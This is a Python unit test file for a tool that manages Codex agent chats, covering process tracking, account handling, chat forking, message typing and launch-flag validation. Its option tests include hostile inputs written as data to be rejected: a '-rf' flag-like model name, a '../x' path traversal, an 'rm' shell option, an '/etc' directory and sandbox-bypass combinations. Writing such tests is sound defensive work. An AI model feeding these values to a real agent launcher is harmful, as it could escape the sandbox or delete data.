                self.sb._codex_same(p, now_wall - 20, 'codex', mono=now_mono - 20, start=1234, boot='boot-1', pid=4000),
                'different boot_id must reject even when mono/wall happen to align after reboot',
            )
            r = {'left': [[4000, now_wall - 20, 'codex', now_mono - 20, 1234, 'boot-1']]}
            self.assertEqual(self.sb.codex_left(r, {4000: p}), [], 'codex_left must drop entries from an earlier boot')

        # 2. After macOS sleep, ps etime (age) and wall clock advance while time.monotonic() pauses.
        real_time, real_mono = self.sb.time.time, self.sb.time.monotonic
        start_wall, start_mono = now_wall - 40, now_mono - 40
        slept = 3600
        with mock.patch.object(self.sb.time, 'time', return_value=now_wall + slept), \
             mock.patch.object(self.sb.time, 'monotonic', return_value=now_mono + 2), \
             mock.patch.object(self.sb, '_pid_alive', return_value=True):
            same_proc = {'ppid': 1, 'name': 'codex', 'age': 40 + slept}
            self.assertTrue(
                self.sb._codex_same(same_proc, start_wall, 'codex', mono=start_mono),
                'real codex process still matches after macOS sleep via wall start time',
            )
            reused_proc = {'ppid': 1, 'name': 'codex', 'age': 1}
            self.assertFalse(
                self.sb._codex_same(reused_proc, start_wall, 'codex', mono=start_mono),
                'reused pid started after wake must not match',
            )
            left_rec = {'left': [[4000, start_wall, 'codex', start_mono, None, None]]}
            self.assertEqual(len(self.sb.codex_left(left_rec, {4000: same_proc})), 1)
            self.assertEqual(self.sb.codex_left(left_rec, {4000: reused_proc}), [])
        self.assertIs(self.sb.time.time, real_time)
        self.assertIs(self.sb.time.monotonic, real_mono)

    def test_a_run_writes_down_which_program_its_wrapper_is(self):
        run = self.running()
        self.sb.claude_procs = lambda: {os.getpid(): {'ppid': 1, 'name': '/x/python3', 'age': 7}}

        class Ended:
            returncode = 0
        at = self.sb.time.time() - 7
        self.sb.codex_run_main(run, out=io.StringIO(), run_proc=lambda *a, **kw: Ended())
        r = self.sb.codex_run_get(run)
        self.assertEqual((r['pid'], r['pid_cmd']), (os.getpid(), '/x/python3'))
        self.assertAlmostEqual(r['pid_at'], at, delta=3)

    def test_a_stop_is_not_confirmed_without_a_list_of_programs(self):
        run = self.running()
        self.sb.codex_run_update(run, {'pid': 500})

        def fails():
            raise OSError('ps')
        for procs in (fails, dict, lambda: {500: {'ppid': 1, 'name': 'python3', 'age': 9}}):
            self.sb.claude_procs = procs
            for verb in ('stop', 'dismiss'):
                with self.assertRaisesRegex(self.sb.RpcError, "Couldn't confirm that this Codex chat stopped"):
                    self.sb.rpc_codex(verb, {'sid': SID_X}, NOW + 1, self.sb.codex_find(SID_X), runner=self.run)
            self.assertEqual((self.shown(), self.run.alive), ([SID_X], {run}))  # still running, so it can be tried again
        self.sb.claude_procs = self.procs
        self.assertTrue(self.sb.rpc_codex('stop', {'sid': SID_X}, NOW + 1, self.sb.codex_find(SID_X), runner=self.run)['ok'])

    def test_fork_starts_codex_fork_and_leaves_the_chat_as_it_was(self):
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.hook('SessionStart', run)
        self.sb.rpc_codex('rename', {'sid': SID_X, 'name': 'Tests'}, NOW, self.sb.codex_find(SID_X), runner=self.run)
        r2 = self.sb.rpc_codex('resume', {'sid': SID_X, 'fork': True}, NOW + 5, self.sb.codex_find(SID_X), runner=self.run)
        res = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r2["job"]}.result.json').read_text())
        self.assertNotEqual(res['bg_id'], run)  # a new run, even with the first one still running
        self.assertNotIn('sid', res)  # its own id comes from its hooks
        self.assertIn(run, self.run.alive)
        rec = self.sb.codex_run_get(res['bg_id'])
        self.assertTrue(rec['name'].endswith('Tests (fork)'))
        argv = self.sb.codex_argv(rec, 'codex')
        self.assertEqual(argv[:5], ['codex', 'fork', '--no-daemon', '-C', str(self.root / 'proj')])
        self.assertEqual(argv[-2:], ['--', SID_X])
        self.assertNotIn('--worktree', argv)
        self.assertEqual(self.sb.codex_find(SID_X)['run'], run)  # the original chat is still its first run
        self.hook('SessionStart', res['bg_id'], session_id=SID_Y)
        self.assertEqual(self.sb.codex_find(SID_Y)['run'], res['bg_id'])
        self.assertIn('codex_fork', self.sb.AGENT_FEATURES)

    def test_rpc_routes_codex_ids_to_codex(self):
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.hook('SessionStart', run)
        self.sb.codex_alive = lambda runner=None: set()
        self.assertEqual(self.sb.rpc({'verb': 'stop', 'sid': SID_X}, NOW, agents=[]), {'ok': True, 'note': 'not running'})
        self.assertFalse(self.sb.rpc({'verb': 'keep', 'sid': SID_X}, NOW, agents=[])['ok'])

    def test_the_hard_limit_stops_only_that_accounts_busy_chats(self):
        self.add()
        self.add('Work')
        r1 = self.start(account='personal')
        r2 = self.start(account='work')
        q = self.tmp / 'sbhome' / 'queue'
        a, b = (json.loads((q / f'{r["job"]}.result.json').read_text())['bg_id'] for r in (r1, r2))
        self.sb.codex_run_update(a, {'status': 'busy', 'sid': SID_X})
        self.sb.codex_run_update(b, {'status': 'busy', 'sid': SID_Y})
        out = self.sb.codex_budget_stop('personal', runner=self.run)
        self.assertEqual([s['bg_id'] for s in out['stopped']], [a])
        self.assertIn(b, self.run.alive)

    def test_the_reaper_keeps_switchboards_codex_chats(self):
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.sb.codex_run_update(run, {'pid': 500})
        procs = {1: {'ppid': 0, 'name': 'launchd'}, 400: {'ppid': 1, 'name': 'tmux'}, 500: {'ppid': 400, 'name': 'python3'},
                 501: {'ppid': 500, 'name': 'codex'}, 502: {'ppid': 501, 'name': 'claude'}, 900: {'ppid': 1, 'name': 'codex'}}
        keep = self.sb.protected_pids([], procs, {})
        self.assertTrue({400, 500, 501, 502} <= keep)
        self.assertNotIn(900, keep)  # a codex Switchboard did not start is not its to keep or end...
        self.assertFalse(self.sb.is_claude_cli('codex'))  # ...and is never a candidate either

    def test_removing_an_account_with_a_running_chat_is_refused(self):
        self.add(auth='api_key')
        self.keys.set('account-personal', 'OPENAI_API_KEY', SECRET)
        r = self.start()
        with self.assertRaises(ValueError):
            self.sb.account_remove({'account': 'personal'}, NOW)
        self.run.alive.clear()
        h = self.chome('personal')
        out = self.sb.account_remove({'account': 'personal'}, NOW)
        self.assertEqual((out['removed'], out['deleted']), ('personal', False))
        self.assertTrue(h.is_dir())
        self.assertEqual(json.loads((h / 'hooks.json').read_text())['hooks'], {})
        self.assertEqual(self.keys.d, {})
        self.assertEqual(self.sb.codex_accounts(), [])
        self.assertTrue(r['ok'])

    def test_the_hubs_terminal_attaches_to_the_tmux_session(self):
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        got = {}
        rc = self.sb.run_term(f'term {run}', isatty=lambda: True, execve=lambda exe, argv, env: got.update(argv=argv))
        self.assertEqual(rc, 0)
        self.assertEqual(got['argv'][-3:], ['attach-session', '-t', f'sb-{run}'])
        self.run.alive.clear()
        self.assertEqual(self.sb.run_term(f'term {run}', isatty=lambda: True, execve=lambda *a: None), self.sb.TERM_LEFT)

    def test_lean_start_for_the_long_lived_wrapper(self):
        self.assertIn("'codex-run'", Path(self.sb.__file__).read_text(encoding='utf-8').split('def lean_argv', 1)[1].split('\n\n')[0])


class OptionsTest(CodexBase):
    GOOD = [{}, {'model': 'gpt-5.5-codex'}, {'effort': 'xhigh'}, {'approval': 'never', 'sandbox': 'read-only'},
            {'approval': 'auto'}, {'approval': 'auto', 'sandbox': 'workspace-write'}, {'bypass': True}, {'search': True},
            {'profile': 'deep-work'}, {'worktree': True}, {'model': None, 'search': False}]
    BAD = [{'model': '-rf'}, {'model': 'a b'}, {'effort': 'ultracode'}, {'approval': 'untrusted'}, {'sandbox': 'none'},
           {'bypass': 'yes'}, {'profile': '../x'}, {'bypass': True, 'sandbox': 'read-only'},
           {'approval': 'auto', 'sandbox': 'danger-full-access'}, {'shell': 'rm'}, 'x']

    def test_the_machine_and_the_server_agree(self):
        for o in self.GOOD:
            self.assertEqual(self.sb.codex_opts(o), flags.parse_codex(o), o)
        for o in self.BAD:
            with self.assertRaises(ValueError, msg=o):
                self.sb.codex_opts(o)
            with self.assertRaises(flags.FlagError, msg=o):
                flags.parse_codex(o)
        self.assertEqual(self.sb.CODEX_EFFORTS, flags.CODEX_EFFORTS)
        self.assertEqual(self.sb.CODEX_APPROVALS, flags.CODEX_APPROVALS)
        self.assertEqual(self.sb.CODEX_SANDBOXES, flags.CODEX_SANDBOXES)
        self.assertEqual(self.sb.CODEX_MODEL_RE.pattern, flags.CODEX_MODEL_RE.pattern)

    def test_flags(self):
        f = self.sb.codex_flags({'approval': 'auto', 'bypass': False, 'profile': 'p', 'add_dirs': ['/a', '/b'], 'worktree': True})
        self.assertEqual(f, ['--approve-for-me', '-p', 'p', '--add-dir', '/a', '--add-dir', '/b', '--worktree'])
        self.assertEqual(self.sb.codex_flags({'bypass': True}), ['--dangerously-bypass-approvals-and-sandbox'])
        self.assertEqual(self.sb.codex_flags({'approval': 'never'}), ['-a', 'never'])
        # --approve-for-me is workspace-write by itself, and Codex 0.180.0 ends when it gets -s beside it (#726)
        self.assertEqual(self.sb.codex_flags({'approval': 'auto', 'sandbox': 'workspace-write'}), ['--approve-for-me'])
        self.assertEqual(self.sb.codex_flags({'approval': 'on-request', 'sandbox': 'read-only'}), ['-a', 'on-request', '-s', 'read-only'])
        for box in ('read-only', 'danger-full-access'):
            with self.assertRaises(ValueError) as e:
                self.sb.codex_flags({'approval': 'auto', 'sandbox': box})
            self.assertIn('only in the workspace-write sandbox', str(e.exception))
        with self.assertRaises(ValueError):  # (#733: a relaunch that added one to the other)
            self.sb.codex_flags({'approval': 'auto', 'bypass': True})
        rec = {'cwd': '/w', 'resume': SID_X, 'opts': {'worktree': True, 'model': 'm'}}
        self.assertEqual(self.sb.codex_argv(rec, 'codex'), ['codex', 'resume', '--no-daemon', '-C', '/w', '-m', 'm', '--', SID_X])
        self.assertEqual(self.sb.codex_argv({'cwd': '/w', 'opts': {}, 'prompt': '-x'}, 'codex'),
                         ['codex', '--no-daemon', '-C', '/w', '--', '-x'])  # a message that looks like a flag stays a message
        self.assertEqual(flags.parse_codex({'add_dirs': ['notes/a']}), {'add_dirs': ['notes/a']})
        with self.assertRaises(flags.FlagError):
            flags.parse_codex({'add_dirs': ['/etc']})
        with self.assertRaises(flags.FlagError):
            flags.parse_codex({'model': 'a'}, 'b')


class AppServerTest(unittest.TestCase):
    def test_json_rpc_over_stdio(self):
        """CodexAppServer against a stand-in that answers the way app-server does (one JSON message a line)."""
        sb = fresh_sb(Path(mkdtemp()))
        script = Path(mkdtemp()) / 'fake_app_server.py'
        script.write_text(
            'import json, sys\n'
            'for line in sys.stdin:\n'
            '    m = json.loads(line)\n'
            '    if "id" not in m: continue\n'
            '    print(json.dumps({"method": "configWarning", "params": {}}), flush=True)\n'
            '    if m["method"] == "account/rateLimits/read":\n'
            '        print(json.dumps({"id": m["id"], "error": {"code": -32600, "message": "codex account authentication required to read rate limits"}}), flush=True)\n'
            '    else:\n'
            '        print(json.dumps({"id": m["id"], "result": {"echo": m["method"]}}), flush=True)\n')
        os.environ['SB_CODEX_EXE'] = sys.executable
        try:
            def popen(argv, **kw):
                return sb.subprocess.Popen([sys.executable, str(script)], **kw)
            with sb.CodexAppServer(Path(mkdtemp()), popen=popen, timeout=20) as c:
                self.assertEqual(c.call('account/read', {}), {'echo': 'account/read'})
                with self.assertRaises(sb.CodexRpcError) as e:
                    c.call('account/rateLimits/read')
                self.assertEqual(e.exception.code, -32600)
        finally:
            os.environ.pop('SB_CODEX_EXE', None)

    @unittest.skipIf(os.name == 'nt', 'Codex chats run on macOS and Linux')
    def test_one_that_hangs_goes_when_the_helper_is_killed(self):
        """The link program ends a helper that takes too long, and a killed helper can't clean up after itself."""
        d = Path(mkdtemp())
        exe = d / 'codex'
        exe.write_text(f'#!{sys.executable}\nimport os, subprocess, sys, time\n'
                       'p = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(120)"])\n'
                       f'open({str(d / "t")!r}, "w").write(f"{{os.getpid()}} {{p.pid}}")\n'
                       f'os.replace({str(d / "t")!r}, {str(d / "pids")!r})\n'
                       'time.sleep(120)\n')
        exe.chmod(0o755)
        sb = fresh_sb(Path(mkdtemp()))
        env = dict(os.environ, SB_HOME=mkdtemp(), PYTHONDONTWRITEBYTECODE='1')
        helper = sb.subprocess.Popen([sys.executable, '-c', f'import sys; sys.path.insert(0, {str(Path(sb.__file__).parent)!r}); import sb\n'
                                      f'with sb.CodexAppServer({mkdtemp()!r}, timeout=60, exe={str(exe)!r}): pass'], env=env)

        def runs(pid):
            out = sb.subprocess.run(['ps', '-o', 'stat=', '-p', str(pid)], capture_output=True, text=True).stdout.strip()
            return bool(out) and not out.startswith('Z')
        pids = []
        try:
            end = time.monotonic() + 30
            while not (d / 'pids').exists() and time.monotonic() < end:
                time.sleep(0.05)
            pids = [int(x) for x in (d / 'pids').read_text().split()]
            time.sleep(0.3)
            self.assertEqual([runs(p) for p in pids], [True, True])
            helper.kill()
            helper.wait(10)
            end = time.monotonic() + 30
            while any(map(runs, pids)) and time.monotonic() < end:
                time.sleep(0.05)
            self.assertEqual([runs(p) for p in pids], [False, False])
        finally:
            helper.kill()
            helper.wait(10)
            for p in pids:
                if runs(p):
                    os.kill(p, 9)

    @unittest.skipIf(os.name == 'nt', 'Codex chats run on macOS and Linux')
    def test_one_that_hangs_while_it_starts_is_ended_with_what_it_started(self):
        """npm's codex is a small program that starts the real one, so both have to go."""
        sb = fresh_sb(Path(mkdtemp()))
        d = Path(mkdtemp())
        script = d / 'hangs.py'
        script.write_text('import os, subprocess, sys, time\n'
                          f'p = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(120)"])\n'
                          f'open({str(d / "t")!r}, "w").write(f"{{os.getpid()}} {{p.pid}}")\n'
                          f'os.replace({str(d / "t")!r}, {str(d / "pids")!r})\n'
                          'time.sleep(120)\n')

        def popen(argv, **kw):
            p = sb.subprocess.Popen([sys.executable, str(script)], **kw)
            end = time.monotonic() + 30
            while not (d / 'pids').exists() and time.monotonic() < end:
                time.sleep(0.05)
            return p

        def runs(pid):  # a program that ended and nobody has collected yet does not count
            out = sb.subprocess.run(['ps', '-o', 'stat=', '-p', str(pid)], capture_output=True, text=True).stdout.strip()
            return bool(out) and not out.startswith('Z')
        pids = []
        try:
            with self.assertRaises(sb.subprocess.TimeoutExpired):
                with sb.CodexAppServer(Path(mkdtemp()), popen=popen, timeout=0.5, exe='codex'):
                    pass
            pids = [int(x) for x in (d / 'pids').read_text().split()]
            end = time.monotonic() + 30
            while any(map(runs, pids)) and time.monotonic() < end:
                time.sleep(0.05)
            self.assertEqual([runs(p) for p in pids], [False, False])
        finally:
            for p in pids:
                if runs(p):
                    os.kill(p, 9)


# ---- the server

MACH = [{'name': 'desk', 'label': 'Desk', 'target': 'me@x', 'os': 'mac'}]
T0 = 1_800_000_000.0


class Machines:
    def __init__(self):
        self.calls = []

    def __call__(self, target, req, timeout):
        self.calls.append(req)
        if req['verb'] == 'list':
            return {'ok': True, 'sessions': [], 'features': ['accounts', 'account_usage', 'codex', 'flags'],
                    'accounts': [{'id': 'default', 'name': 'Default', 'default': True},
                                 {'id': 'personal', 'name': 'Personal', 'agent': 'codex', 'installed': True, 'no_five_hour': True,
                                  'limits': {'five_hour': None, 'seven_day': 55, 'seven_day_reset': T0 + 86400, 'updated': T0,
                                             'no_five_hour': True},
                                  'usage': {'v': 1, 'at': T0, 'plan': 'free', 'limits': [{'kind': 'weekly_all', 'pct': 55, 'reset': T0 + 86400}],
                                            'no_session': True, 'credits': {'has': False, 'unlimited': False, 'balance': None}}}]}
        if req['verb'] == 'start':
            return {'ok': True, 'job': 'abcdefabcdef'}
        if req['verb'] == 'job':
            return {'ok': True, 'state': 'done', 'bg_id': 'ab' * 10}
        return {'ok': True}


class ServerCodexTest(unittest.TestCase):
    def setUp(self):
        self.m, self.clock = Machines(), [T0]
        self.cfg, self.state = Path(mkdtemp()), Path(mkdtemp())
        self.f = fleet.Fleet(MACH, self.m, clock=lambda: self.clock[0])
        self.app = server.App(self.f, state_dir=self.state, web_dir=self.state, clock=lambda: self.clock[0], cfg_dir=self.cfg,
                              pusher=lambda *a: None)
        self.app._refresh_soon = lambda *a, **k: None
        self.f.poll()

    def test_a_codex_account_reaches_the_apps_with_its_own_fields(self):
        a = next(x for x in self.f.state['desk']['accounts'] if x['id'] == 'personal')
        self.assertEqual((a['agent'], a['installed'], a['no_five_hour']), ('codex', True, True))
        self.assertTrue(a['limits']['no_five_hour'])
        self.assertTrue(a['usage']['no_session'])
        self.assertEqual(a['usage']['credits'], {'has': False, 'unlimited': False, 'balance': None})

    def wait_start(self):
        for _ in range(200):
            sent = [r for r in self.m.calls if r['verb'] == 'start']
            if sent:
                return sent[-1]
            threading.Event().wait(0.02)
        self.fail('no start went out')

    def test_auto_accepts_only_windows_helpers_that_support_codex(self):
        auto = self.app.feat.auto
        machine = dict(name='desk', os='windows', online=True, features=['codex'],
                       accounts=[dict(id='personal', agent='codex')])
        auto.set_setting('desk', {'on': True})
        with mock.patch.object(auto, 'caps', return_value={'repos': ['proj']}), \
                mock.patch.object(self.app.fleet, 'snapshot', return_value={'machines': [machine]}):
            with self.assertRaisesRegex(server.HttpError, 'Auto'):
                auto.route('hello', 'proj', account='personal', codex=True)
            machine['features'].append('codex_windows')
            pick = auto.route('hello', 'proj', account='personal', codex=True)
            self.assertEqual(pick['machine'], 'desk')

    def test_auto_stays_on_the_codex_account(self):
        self.app.feat.auto.set_setting('desk', {'on': True})
        with mock.patch.object(self.app.feat.auto, 'caps', return_value={'repos': ['proj']}), \
                mock.patch.object(self.app.feat.auto, 'ask_claude') as other:
            self.app.post('/api/new', {'machine': 'auto', 'account': 'personal', 'agent': 'codex', 'folder': 'proj', 'prompt': 'hi'})
            sent = self.wait_start()
            self.assertEqual((sent['agent'], sent['account'], sent['folder']), ('codex', 'personal', 'proj'))
            other.assert_not_called()

    def test_windows_codex_requires_the_new_helper(self):
        with mock.patch.object(self.app, '_os', return_value='windows'):
            req = {'machine': 'desk', 'folder': 'proj', 'agent': 'codex', 'prompt': 'hi'}
            with self.assertRaisesRegex(server.HttpError, 'Update Switchboard'):
                self.app.post('/api/new', req)
            self.f.state['desk']['features'] = ['accounts', 'codex', 'codex_windows', 'flags']
            self.assertTrue(self.app.post('/api/new', req)['ok'])
            self.assertEqual(self.wait_start()['agent'], 'codex')

    def test_new_with_codex_options(self):
        r = self.app.post('/api/new', {'machine': 'desk', 'folder': 'proj', 'agent': 'codex', 'model': 'gpt-5.5-codex',
                                       'codex': {'effort': 'high', 'sandbox': 'workspace-write'}, 'prompt': 'hi'})
        self.assertTrue(r['ok'])
        sent = self.wait_start()
        self.assertEqual(sent['agent'], 'codex')
        self.assertEqual(sent['codex'], {'model': 'gpt-5.5-codex', 'effort': 'high', 'sandbox': 'workspace-write'})
        self.assertNotIn('flags', sent)
        self.assertNotIn('mode', sent)

    def test_new_codex_chat_with_chrome(self):
        # the New sheet's Claude in Chrome switch, sent at the top as for a Claude chat, or among the Codex options
        for body in ({'chrome': True}, {'codex': {'chrome': True}}):
            self.m.calls.clear()
            r = self.app.post('/api/new', dict({'machine': 'desk', 'folder': 'proj', 'agent': 'codex', 'prompt': 'hi'}, **body))
            self.assertTrue(r['ok'])
            self.assertEqual(self.wait_start()['codex'], {'chrome': True})

    def test_a_codex_account_makes_it_a_codex_chat(self):
        self.app.post('/api/new', {'machine': 'desk', 'folder': '', 'account': 'personal'})
        sent = self.wait_start()
        self.assertEqual((sent['agent'], sent['account']), ('codex', 'personal'))

    def test_bad_codex_requests(self):
        for body in ({'machine': 'desk', 'agent': 'codex', 'codex': {'sandbox': 'none'}},
                     {'machine': 'desk', 'agent': 'codex', 'account': 'default'},
                     {'machine': 'auto', 'agent': 'codex'},
                     {'machine': 'desk', 'agent': 'gemini'}):
            with self.assertRaises(server.HttpError, msg=body):
                self.app.post('/api/new', body)

    def test_accounts_add_passes_the_agent(self):
        self.app.post('/api/accounts', {'op': 'add', 'machine': 'desk', 'name': 'Work', 'agent': 'codex'})
        sent = [r for r in self.m.calls if r['verb'] == 'account_add'][-1]
        self.assertEqual(sent['agent'], 'codex')


class CodexSendTest(CodexBase):
    """A message typed into a running chat's own box. The terminal here is a small copy of what the real program does;
    scripts/checks/real-codex-send.py tries the same with the real one."""
    LINE = '\u2500' * 60

    def view(self, box='', over=(), under=('  gpt \u00b7 ~/work', '  ? for shortcuts'), first='\u203a', cursor=True):
        rows = [*over, self.LINE, *(f'{first if i == 0 else " "} {t}' for i, t in enumerate(box.split('\n'))), self.LINE, *under]
        if not box and first != '!':
            rows[len(over) + 1] = f'{first} \x1b[2mAsk Codex to do anything\x1b[0m'
        return self.sb._CodexView('\n'.join(rows), 2, len(over) + 1, cursor)

    def test_the_box_is_seen_only_where_a_message_can_be_typed(self):
        self.assertEqual(self.view().box, '')
        self.assertEqual(self.view('a draft\nof two').box, 'a draft\n  of two')
        self.assertEqual((self.view('ls', first='!').box, self.view('ls', first='!').shell), ('ls', True))
        self.assertIsNone(self.view(cursor=False).box)
        self.assertIsNone(self.view('notes', under=('  tab or esc to clear notes | enter to submit answer',)).box)
        ask = '\n'.join(['  Run this?', '\u203a 1. Yes, proceed (y)', '  2. No', '  Press enter to confirm or esc to cancel'])
        self.assertIsNone(self.sb._CodexView(ask, 0, 1).box)

    def test_messages_codex_keeps_for_later_are_read_from_over_the_box(self):
        over = ['\u2022 Working (3s)', '', '\u2022 Messages to be submitted after next tool call (press esc)', '  \u21b3 one', '  \u21b3 two',
                '', '    lines', '    \u2026', '']
        self.assertEqual(self.view(over=over).kept(), ['one', 'twolines\u2026'])
        self.assertEqual(self.view(over=['  \u21b3 not one of them']).kept(), [])
        page = ['\u203a two', '  lines', '', '\u2022 two lines']
        self.assertEqual((self.view('two lines', over=page).said('two\nlines'), self.view('two').said('two')), (1, 0))

    def test_a_line_of_the_chats_file_is_the_message_or_holds_it(self):
        def line(*content, at='2026-12-31T10:00:05.000Z', kind='UserMessage'):
            return json.dumps(dict(timestamp=at, type='event_msg', payload=dict(type='item_completed', item=dict(type=kind, content=list(content))))).encode()
        words = lambda t: dict(type='text', text=t)  # noqa: E731
        since = self.sb._ts('2026-12-31T10:00:00.000Z')
        said = self.sb._codex_said
        self.assertTrue(said(line(words('hi there')), ' hi there ', since))
        self.assertTrue(said(line(words('one\nhi there\nthree')), 'hi there', since))
        self.assertFalse(said(line(words('hi there'), at='2026-12-31T09:00:00.000Z'), 'hi there', since), 'said before')
        self.assertFalse(said(line(words('say hi there')), 'hi there', since))
        self.assertFalse(said(line(words('hi there'), kind='AgentMessage'), 'hi there', since))
        self.assertTrue(said(line(dict(type='local_image', path='/tmp/x.png')), '/made/up.png', since))

    def terminal(self, box='', takes=True, shell=False):
        test = self

        class Term:
            settle = 0

            def __init__(self):
                self.box, self.shell, self.history, self.kept, self.pressed, self.pasted = box, shell, [], [], [], []

            def look(self):
                over = ['\u2022 Messages to be submitted after next tool call', *(f'  \u21b3 {k}' for k in self.kept)] if self.kept else []
                return test.view(self.box, over, first='!' if self.shell else '\u203a')

            def press(self, view, key):
                self.pressed.append(key)
                if key == 'C-c':
                    test.assertTrue(self.box, 'Ctrl+C in an empty box ends the turn')
                    self.history.append((self.box, self.shell))
                    self.box, self.shell = '', False
                elif key == 'BSpace':
                    self.shell = False
                elif key == 'Up':
                    self.box, self.shell = self.history.pop()
                elif key == 'Enter':
                    self.history.append((self.box, False))
                    if takes:
                        self.kept.append(self.box.strip())
                    self.box = ''
                return True

            def paste(self, view, text):
                self.pasted.append(text)
                self.box += text.rstrip()
                return True
        return Term()

    def type(self, term, text='hello'):
        now, said = [0.0], {}
        rec = dict(run='r1', status='busy', created=1, transcript=None)
        with mock.patch.object(self.sb, 'codex_run_get', return_value=rec):
            out = self.sb._codex_type(rec, term, text, said, lambda: now[0], lambda s: now.__setitem__(0, now[0] + s))
        return out, said.get('why')

    def test_a_message_is_typed_once_and_a_draft_comes_back(self):
        t = self.terminal()
        self.assertEqual(self.type(t), ('sent', None))
        self.assertEqual((t.pressed, t.pasted), (['Enter'], ['hello ']))
        for draft, shell in (('my draft', False), ('echo mine', True)):
            t = self.terminal(draft, shell=shell)
            self.assertEqual(self.type(t), ('sent', None))
            self.assertEqual((t.kept, t.box, t.shell), (['hello'], draft, shell))
            self.assertEqual(t.pressed, ['C-c', 'Enter', 'Up', 'Up'])

    def test_commands_go_in_as_words(self):
        for text in ('/compact', '!rm x'):
            t = self.terminal()
            self.assertEqual(self.type(t, text), ('sent', None))
            self.assertEqual(t.pasted, [f' {text} '])

    def test_without_proof_enter_is_not_pressed_again(self):
        t = self.terminal(takes=False)
        self.assertEqual(self.type(t), ('unclear', None))
        self.assertEqual(t.pressed, ['Enter'])

    def test_nothing_is_pressed_in_a_menu_or_while_someone_types(self):
        t, n = self.terminal(), [0]
        t.look = lambda: self.view(cursor=False, under=('  Press enter to confirm or esc to go back',))
        self.assertEqual(self.type(t), ('later', 'menu'))

        def typing():
            n[0] += 1
            return self.view('x' * (1 + n[0] // 10 % 50))
        t.look = typing
        self.assertEqual(self.type(t), ('later', 'typing'))
        self.assertEqual((t.pressed, t.pasted), ([], []))

    def test_a_chat_that_does_not_run_or_asks_something_gets_nothing(self):
        rec = dict(run='r1', status='busy')
        with mock.patch.object(self.sb, '_codex_type', side_effect=AssertionError), mock.patch.object(self.sb, 'codex_alive', return_value={'r1'}):
            self.assertEqual(self.sb._codex_send(dict(rec, ended=1), 'x', {}), 'queue')
            self.assertEqual(self.sb._codex_send(dict(rec, run='r2'), 'x', {}), 'queue')
            said = {}
            with mock.patch.object(self.sb, 'codex_status_now', return_value='waiting'), mock.patch.object(self.sb, 'IS_WIN', False):
                self.assertEqual((self.sb._codex_send(rec, 'x', said), said), ('later', {'why': 'question'}))


if __name__ == '__main__':
    unittest.main()
